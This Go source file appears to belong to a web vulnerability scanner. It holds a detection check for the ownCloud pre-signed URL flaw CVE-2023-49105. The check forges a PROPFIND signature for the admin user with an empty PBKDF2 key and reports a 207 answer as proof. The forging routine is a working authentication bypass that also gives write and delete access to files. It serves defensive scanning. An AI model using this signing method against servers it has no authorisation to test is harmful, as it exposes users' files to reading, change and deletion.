package apps

import (
	"context"
	"crypto/pbkdf2"
	"crypto/sha512"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(OwnCloudSignedURL{}) }

const ruleOwnCloudSignedURL = "app.owncloud.cve-2023-49105"

// OwnCloudSignedURL checks ownCloud Server for CVE-2023-49105 (10.6.0 to
// 10.13.0): a pre-signed WebDAV URL is checked against the user's signing
// key, which a user who never made one doesn't have (the default): the
// signature is then PBKDF2 over the URL with an empty key, which anyone
// computes. Knowing a user's name gives their files, to read, change and
// delete, without credentials.
//
// On ownCloud (its status.php; a version outside 10.6.0 to 10.13.0 is
// skipped), it sends PROPFIND (Depth: 0) for admin's files, refused
// without credentials, then pre-signed for admin with an empty key (and
// one PBKDF2 round, which OC-Algo lets it ask for): the folder's
// properties (207) answered that way are the finding. It reads the folder's
// own properties, not its contents. Validated on 10.12.1 and 10.13.4 in
// test/labs/owncloud.
type OwnCloudSignedURL struct{}

func (OwnCloudSignedURL) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.owncloud-signed-url",
		Name: "ownCloud pre-signed URL with an empty signing key (CVE-2023-49105)",
		Description: "On ownCloud, sends PROPFIND for admin's files pre-signed with an empty key: answered (207) where it " +
			"is refused without credentials means anyone reaches a user's files knowing their name.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "owncloud", "php", "auth"},
		Rules:         []string{ruleOwnCloudSignedURL},
	}
}

// owncloudPresign signs path's PROPFIND for user with an empty key, as
// ownCloud's Verifier checks it for scheme and the target's host.
func owncloudPresign(scheme, host, path, user string, now time.Time) string {
	// ownCloud hashes http_build_query of the parameters in the order sent.
	qp := "OC-Credential=" + url.QueryEscape(user) + "&OC-Verb=PROPFIND&OC-Expires=1200&OC-Date=" +
		url.QueryEscape(now.UTC().Format("2006-01-02T15:04:05.000Z"))
	signed := scheme + "://" + host + path + "?" + qp
	key, _ := pbkdf2.Key(sha512.New, signed, nil, 1, 32)
	return qp + "&OC-Signature=" + hex.EncodeToString(key) + "&OC-Algo=PBKDF2/1-SHA512"
}

func (OwnCloudSignedURL) Run(ctx context.Context, env *engine.Env) error {
	st, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/status.php"}).String())
	if err != nil || st.Response.StatusCode != http.StatusOK {
		return nil
	}
	var s struct {
		Version     string `json:"versionstring"`
		ProductName string `json:"productname"`
	}
	if json.Unmarshal(st.Body, &s) != nil || !strings.Contains(s.ProductName, "ownCloud") {
		return nil
	}
	if pv, ok := versions.ParseVersion(s.Version); ok {
		lo, _ := versions.ParseVersion("10.6.0")
		hi, _ := versions.ParseVersion("10.13.0")
		if versions.Compare(pv, lo) < 0 || versions.Compare(pv, hi) > 0 {
			env.Note("ownCloud " + s.Version + " is outside 10.6.0 to 10.13.0: CVE-2023-49105 not tried")
			return nil
		}
	}
	const user = "admin"
	path := env.Target.ResolveReference(&url.URL{Path: "/remote.php/dav/files/" + user + "/"}).Path
	propfind := func(query string) (int, *finding.Evidence) {
		u := env.Target.ResolveReference(&url.URL{Path: path, RawQuery: query}).String()
		req, err := http.NewRequestWithContext(ctx, "PROPFIND", u, nil)
		if err != nil {
			return 0, nil
		}
		req.Header.Set("Depth", "0")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return 0, nil
		}
		ev := ex.Evidence()
		if !strings.Contains(string(ex.Body), "<d:multistatus") {
			return ex.Response.StatusCode, &ev
		}
		return http.StatusMultiStatus, &ev
	}
	if code, _ := propfind(""); code == 0 || code == http.StatusMultiStatus {
		return nil // unreachable, or open anyway
	}
	for _, scheme := range []string{env.Target.Scheme, map[string]string{"http": "https", "https": "http"}[env.Target.Scheme]} {
		query := owncloudPresign(scheme, env.Target.Host, path, user, time.Now())
		code, ev := propfind(query)
		if code != http.StatusMultiStatus {
			continue
		}
		ev.Highlight = "<d:multistatus"
		ev.Data = map[string]string{"version": s.Version, "user": user,
			"shown": "PROPFIND for admin's files, refused without credentials, was answered pre-signed with an empty key"}
		env.Emit(finding.Finding{RuleID: ruleOwnCloudSignedURL, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: ev.Request.URL, Method: "PROPFIND", Parameter: "OC-Signature", ParameterIn: "query"},
			Evidence: *ev})
		return nil
	}
	return nil
}
